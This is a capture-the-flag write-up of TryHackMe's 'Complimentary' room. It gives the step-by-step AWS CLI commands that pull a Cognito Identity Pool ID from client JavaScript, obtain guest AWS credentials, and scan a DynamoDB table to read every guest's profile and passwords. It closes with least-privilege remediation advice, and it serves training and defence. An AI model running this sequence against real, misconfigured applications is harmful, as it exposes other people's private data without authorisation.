# Complimentary-Hacker-Holiday--Cybersecurity-Learning-Journey
A write-up for the **Complimentary** room from TryHackMe's *Hacker Holiday Challenge*.


> **Cloud Security / AWS / Cognito Misconfiguration / DynamoDB**

The challenge demonstrates how a seemingly harmless "free" wellness application can expose sensitive customer information when **AWS Cognito guest access is incorrectly configured**.

---

## 📌 Room Overview

**Room:** Complimentary
**Platform:** TryHackMe
**Category:** Cloud Security
**Focus:** AWS Cognito, IAM, DynamoDB, S3, temporary credentials
**Difficulty:** Beginner / Intermediate

### Scenario

The Byte Lotus Wellness application requires no account or login.

Instead, every visitor automatically receives AWS credentials through an **Amazon Cognito Identity Pool**.

The application then uses those credentials to access a DynamoDB table containing guest information.

The security flaw is that the unauthenticated Cognito role has excessive permissions.

Instead of being restricted to the current guest's record, the role can read **every profile in the DynamoDB table**.

---

# 🎯 Objectives

The room provides three main objectives:

1. Discover how the application obtains AWS credentials.
2. Obtain the temporary Cognito credentials.
3. Use those credentials to access more data than the application intended.

The final objective is to retrieve the flag stored in another guest's profile.

---

# 🔎 1. Initial Enumeration

The target provided by the room was:

```text
complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com
```

I first checked the web application:

```bash
curl -i 'http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/'
```

The server responded successfully and revealed the **Byte Lotus Wellness** application.

The page contained:

```text
Your free wellness dashboard

No account needed — we set you up as a guest the moment you arrived.
```

This was an important clue.

There was no traditional authentication system, so the application had to be obtaining some form of identity or credentials automatically.

---

# 🧩 2. Inspecting JavaScript

The HTML referenced:

```text
app.js
```

I downloaded it:

```bash
curl -s \
'http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/app.js' \
-o /tmp/app.js
```

Then inspected it:

```bash
cat /tmp/app.js
```

The JavaScript immediately revealed the AWS configuration.

Important values included:

```javascript
const IDENTITY_POOL_ID =
"us-east-1:836c0949-292d-485b-b532-52d5ca7bb688";

const AWS_REGION = "us-east-1";

const TABLE_NAME =
"complimentary-GuestWellnessProfiles";
```

The application created credentials using:

```javascript
AWS.config.credentials = new AWS.CognitoIdentityCredentials({
    IdentityPoolId: IDENTITY_POOL_ID,
});
```

This revealed the authentication mechanism:

```text
Browser
   │
   ▼
Amazon Cognito Identity Pool
   │
   ▼
Temporary AWS Credentials
   │
   ▼
Amazon DynamoDB
   │
   ▼
Guest Wellness Profiles
```

---

# 🔐 3. Discovering the Cognito Identity

The Identity Pool ID was publicly exposed in the client-side JavaScript.

I requested an identity from the pool:

```bash
aws cognito-identity get-id \
  --identity-pool-id \
  us-east-1:836c0949-292d-485b-b532-52d5ca7bb688 \
  --region us-east-1
```

The server returned a temporary Cognito Identity ID.

Example:

```text
us-east-1:<temporary-identity-id>
```

This demonstrated that the pool allowed **unauthenticated/guest identities**.

---

# 🔑 4. Obtaining Temporary AWS Credentials

Using the identity ID:

```bash
aws cognito-identity get-credentials-for-identity \
  --identity-id '<IDENTITY_ID>' \
  --region us-east-1
```

AWS returned temporary credentials containing:

```text
AccessKeyId
SecretKey
SessionToken
Expiration
```

### ⚠️ Security Note

These credentials are temporary and specific to the challenge environment.

They should **never be committed to GitHub**.

For this write-up, all credentials have been removed/redacted.

---

# 👤 5. Identifying the Assigned IAM Role

After configuring the temporary credentials locally, I verified the AWS identity:

```bash
export AWS_ACCESS_KEY_ID='<REDACTED>'
export AWS_SECRET_ACCESS_KEY='<REDACTED>'
export AWS_SESSION_TOKEN='<REDACTED>'
export AWS_DEFAULT_REGION='us-east-1'
```

Then:

```bash
aws sts get-caller-identity
```

The response identified the assumed role as:

```text
arn:aws:sts::<ACCOUNT_ID>:assumed-role/complimentary-cognito-unauth-role/CognitoIdentityCredentials
```

This was a major finding.

The application was assigning unauthenticated visitors the role:

```text
complimentary-cognito-unauth-role
```

---

# 🚫 6. Testing Permissions

I first attempted to enumerate DynamoDB tables:

```bash
aws dynamodb list-tables \
  --region us-east-1
```

This returned:

```text
AccessDeniedException
```

The role was not permitted to perform:

```text
dynamodb:ListTables
```

At first this looked like good security.

However, the application JavaScript had already disclosed the exact DynamoDB table name:

```text
complimentary-GuestWellnessProfiles
```

So instead of enumerating tables, I tested direct access.

---

# 💥 7. Exploiting Excessive DynamoDB Permissions

I executed:

```bash
aws dynamodb scan \
  --table-name complimentary-GuestWellnessProfiles \
  --region us-east-1
```

The request succeeded.

This was the critical vulnerability.

The unauthenticated Cognito role could perform:

```text
dynamodb:Scan
```

against the entire guest profile table.

Instead of accessing only the current user's information, the role could retrieve **all guest records**.

---

# 📊 8. Exposed Guest Information

The DynamoDB table contained multiple profiles.

The records included sensitive fields such as:

```text
guest_id
name
email
phone
location
password
notes
```

For example, the scan revealed multiple guest records:

```text
guest-vibe
guest-lambo
guest-vip-042
guest-patch
guest-ponzi
```

The important observation was that the application's guest role could access data belonging to **other guests**.

---

# 🚩 9. Retrieving the Flag

One of the records contained a particularly revealing note.

The profile belonging to:

```text
Guest VIP-042
```

contained a note indicating that the application's guest role could read every profile.

The flag was:

```text
THM{fr33_app_fr33_d4t4!}
```

---

# 🏆 Flag

```text
THM{fr33_app_fr33_d4t4!}
```

---

# 🧠 Vulnerability Analysis

The core issue was not that Cognito guest access existed.

The problem was **excessive permissions assigned to the unauthenticated role**.

The application effectively implemented:

```text
Visitor
   │
   ├── Cognito Identity Pool
   │
   ▼
Unauthenticated IAM Role
   │
   ├── DynamoDB GetItem
   └── DynamoDB Scan  ← excessive access
             │
             ▼
     ALL guest profiles
```

The application intended something closer to:

```text
Guest
   │
   ▼
Cognito Identity
   │
   ▼
Restricted IAM Role
   │
   ▼
Only the guest's own DynamoDB record
```

---

# 🔍 Why `GetItem` Was Not Enough

The application itself used:

```javascript
dynamodb.getItem(...)
```

with a specific key:

```javascript
Key: {
    guest_id: {
        S: guestId()
    }
}
```

This suggests the intended behavior was:

```text
Guest A → Guest A record
```

However, the IAM policy allowed a much broader operation:

```text
Guest A → Scan table → Guest A
                         Guest B
                         Guest C
                         Guest D
                         Guest E
```

The application's frontend restriction was therefore **not a security boundary**.

The real security boundary had to be enforced by AWS IAM.

---

# ☁️ AWS Security Lessons

## 1. Never trust client-side restrictions

The application JavaScript exposed:

```text
Identity Pool ID
Region
DynamoDB table name
```

This information is not necessarily secret.

Client-side code should always be considered public.

Security must be enforced server-side.

---

## 2. Cognito unauthenticated roles require strict permissions

Guest access can be useful, but the associated IAM role must follow **least privilege**.

A guest role should not be able to scan an entire customer database.

---

## 3. `dynamodb:Scan` is highly sensitive

A permission such as:

```text
dynamodb:Scan
```

can expose every item in a DynamoDB table.

For sensitive datasets, this should generally be avoided unless there is a strong business requirement.

---

## 4. Application logic is not authorization

The JavaScript attempted to restrict access through:

```javascript
guestId()
```

But an attacker does not have to use the application's intended interface.

They can interact directly with AWS APIs using the credentials provided to them.

---

# 🛡️ Recommended Remediation

A secure implementation should:

### Restrict IAM permissions

Remove unnecessary permissions such as:

```text
dynamodb:Scan
```

and:

```text
dynamodb:Query
```

when they are not required.

### Use least privilege

The guest role should only be able to access the minimum resources required.

### Enforce authorization server-side

Do not rely on:

```text
localStorage
JavaScript
frontend logic
hidden UI elements
```

for access control.

### Avoid storing plaintext passwords

The DynamoDB records contained passwords directly.

This is a serious security issue.

Passwords should never be stored in plaintext.

### Protect sensitive customer data

The following should be treated as sensitive:

```text
Email
Phone
Location
Passwords
Personal notes
```

---

# 🧰 Tools Used

```text
AWS CLI
curl
Amazon Cognito
AWS STS
Amazon DynamoDB
S3 Website Hosting
Linux Terminal
```

---

# 📚 Key Commands

### Download application JavaScript

```bash
curl -s \
'http://<TARGET-S3-WEBSITE>/app.js' \
-o /tmp/app.js
```

### Extract AWS configuration

```bash
grep -Ein \
'cognito|identity|credential|dynamodb|aws|region|access|secret|token|table' \
/tmp/app.js
```

### Obtain Cognito Identity

```bash
aws cognito-identity get-id \
  --identity-pool-id '<IDENTITY_POOL_ID>' \
  --region us-east-1
```

### Obtain temporary credentials

```bash
aws cognito-identity get-credentials-for-identity \
  --identity-id '<IDENTITY_ID>' \
  --region us-east-1
```

### Identify current AWS role

```bash
aws sts get-caller-identity
```

### Test DynamoDB table access

```bash
aws dynamodb scan \
  --table-name '<TABLE_NAME>' \
  --region us-east-1
```

---

# 🧭 Attack Path Summary

```text
S3 Website
    │
    ▼
Inspect app.js
    │
    ▼
Discover Cognito Identity Pool
    │
    ▼
Request unauthenticated Cognito Identity
    │
    ▼
Obtain temporary AWS credentials
    │
    ▼
Identify IAM role
    │
    ▼
Test DynamoDB permissions
    │
    ▼
Directly scan known table
    │
    ▼
Read every guest profile
    │
    ▼
Find another guest's record
    │
    ▼
🚩 THM{fr33_app_fr33_d4t4!}
```

---

# 🎓 Skills Demonstrated

* AWS Cloud Security
* Amazon Cognito
* Cognito Identity Pools
* Unauthenticated AWS Access
* IAM Role Enumeration
* Temporary AWS Credentials
* AWS STS
* DynamoDB Enumeration
* DynamoDB Access Control
* S3 Static Website Enumeration
* Cloud Misconfiguration Analysis
* Least Privilege
* Sensitive Data Exposure

---

# 💡 Final Takeaway

The most important lesson from **Complimentary** is that a cloud application does not need a traditional login screen to have an authentication and authorization problem.

The application automatically issued AWS credentials to every visitor.

Those credentials were intended to provide limited access to the current guest's information, but the associated IAM role was overly permissive and allowed access to the entire DynamoDB table.

The result was a classic **cloud authorization failure**:

```text
"Free access"
      ↓
Temporary AWS credentials
      ↓
Over-permissive IAM role
      ↓
DynamoDB Scan
      ↓
Everyone's data
```

The room is a good practical demonstration of why **Cognito configuration + IAM least privilege + server-side authorization** are critical when building AWS applications.

---

## 🚩 Flag

```text
THM{fr33_app_fr33_d4t4!}
```

---

LinkedIn:[https://www.linkedin.com/feed/update/urn:li:activity:7488428765434462209/]

X: [https://x.com/charisma1385/status/2082658662976237751]

---


```text
#TryHackMe
#CyberSecurity
#CloudSecurity
#AWS
#AmazonCognito
#AWSIAM
#DynamoDB
#S3
#CloudMisconfiguration
#IAM
#Security
#CTF
#EthicalHacking
#PenetrationTesting
#LearningInPublic
```
